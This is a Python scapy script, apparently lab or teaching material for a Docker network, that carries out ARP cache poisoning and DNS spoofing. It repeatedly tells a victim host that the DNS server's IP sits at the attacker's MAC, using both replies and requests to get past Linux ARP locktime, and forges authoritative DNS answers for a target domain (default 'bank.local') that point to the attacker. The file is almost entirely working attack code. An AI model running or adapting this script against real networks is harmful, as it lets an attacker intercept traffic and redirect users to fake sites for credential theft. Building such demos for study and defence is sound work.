#!/usr/bin/env python3
"""ARP + DNS spoofing demo for a Docker LAN (victim / dns / attacker).

We poison the victim's ARP cache so the DNS server's IP maps to our MAC.
The victim's DNS queries then land here instead of the real resolver, and we
answer them with our own IP.
"""

import os
import sys
import threading
import time

from scapy.all import (
    ARP,
    DNS,
    DNSQR,
    DNSRR,
    IP,
    UDP,
    Ether,
    conf,
    get_if_hwaddr,
    sendp,
    sniff,
    srp,
)

VICTIM_IP = os.environ.get("VICTIM_IP", "172.28.0.10")
DNS_IP = os.environ.get("DNS_IP", "172.28.0.20")
ATTACKER_IP = os.environ.get("ATTACKER_IP", "172.28.0.30")
TARGET_DOMAIN = os.environ.get("TARGET_DOMAIN", "bank.local")
POISON_INTERVAL = float(os.environ.get("POISON_INTERVAL", "1.5"))

IFACE = conf.iface


def log(msg: str) -> None:
    print(f"[attacker] {msg}", flush=True)


def resolve_mac(ip: str, retries: int = 20) -> str:
    """Keep ARP-requesting until `ip` answers."""
    for attempt in range(1, retries + 1):
        ans, _ = srp(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
            timeout=1,
            verbose=False,
            iface=IFACE,
        )
        for _, rcv in ans:
            return rcv.hwsrc
        log(f"  ...still waiting for ARP reply from {ip} (try {attempt}/{retries})")
        time.sleep(1)
    raise RuntimeError(f"Could not resolve MAC for {ip}")


def poison_loop(victim_mac: str, attacker_mac: str) -> None:
    """Repeatedly tell the victim that DNS_IP lives at our MAC.

    Each cycle sends both an ARP reply (op=2) and a request (op=1) sourced
    from DNS_IP. Linux also learns from the sender field of incoming requests,
    which gets past the locktime that otherwise drops unsolicited replies.
    """
    fake_reply = Ether(src=attacker_mac, dst=victim_mac) / ARP(
        op=2,
        hwsrc=attacker_mac,
        psrc=DNS_IP,
        hwdst=victim_mac,
        pdst=VICTIM_IP,
    )
    fake_request = Ether(src=attacker_mac, dst=victim_mac) / ARP(
        op=1,
        hwsrc=attacker_mac,
        psrc=DNS_IP,
        hwdst=victim_mac,
        pdst=VICTIM_IP,
    )
    sent = 0
    while True:
        sendp([fake_reply, fake_request], iface=IFACE, verbose=False)
        sent += 1
        if sent % 10 == 1:
            log(f"poisoned ARP #{sent}: {VICTIM_IP} now thinks {DNS_IP} is at {attacker_mac}")
        time.sleep(POISON_INTERVAL)


def make_response(query, attacker_mac: str, victim_mac: str):
    """Forge an A-record answer pointing the query at us."""
    qname = query[DNSQR].qname
    return (
        Ether(src=attacker_mac, dst=victim_mac)
        / IP(src=DNS_IP, dst=VICTIM_IP)
        / UDP(sport=53, dport=query[UDP].sport)
        / DNS(
            id=query[DNS].id,
            qr=1,
            aa=1,
            qd=query[DNS].qd,
            an=DNSRR(rrname=qname, ttl=60, rdata=ATTACKER_IP),
        )
    )


def make_dns_handler(attacker_mac: str, victim_mac: str):
    def handle(pkt):
        if not (pkt.haslayer(DNS) and pkt.haslayer(DNSQR) and pkt.haslayer(IP)):
            return
        if pkt[IP].src != VICTIM_IP:
            return
        if pkt[DNS].qr != 0:  # questions only, not answers
            return
        qname = pkt[DNSQR].qname.decode(errors="replace").rstrip(".")
        if not qname.endswith(TARGET_DOMAIN):
            return
        spoofed = make_response(pkt, attacker_mac, victim_mac)
        sendp(spoofed, iface=IFACE, verbose=False)
        log(f"FORGED reply: {qname} -> {ATTACKER_IP}  (txid={pkt[DNS].id})")

    return handle


def main() -> int:
    attacker_mac = get_if_hwaddr(IFACE)
    log(f"interface={IFACE}  attacker_mac={attacker_mac}")
    log(f"victim={VICTIM_IP}  dns={DNS_IP}  target={TARGET_DOMAIN}")

    log(f"resolving victim MAC ({VICTIM_IP}) ...")
    victim_mac = resolve_mac(VICTIM_IP)
    log(f"  victim_mac={victim_mac}")

    log(f"resolving real DNS MAC ({DNS_IP}) ...")
    dns_mac = resolve_mac(DNS_IP)
    log(f"  dns_mac={dns_mac}  (the MAC we'll impersonate)")

    threading.Thread(
        target=poison_loop, args=(victim_mac, attacker_mac), daemon=True
    ).start()
    log("ARP poisoner running.")

    handler = make_dns_handler(attacker_mac, victim_mac)
    log("Sniffing for DNS queries from the victim ... (Ctrl-C to stop)")
    # No BPF filter: scapy can't load Alpine's libpcap to set one, so we
    # filter in the handler instead. Fine for a demo's traffic volume.
    try:
        sniff(iface=IFACE, prn=handler, store=False)
    except KeyboardInterrupt:
        log("stopped.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
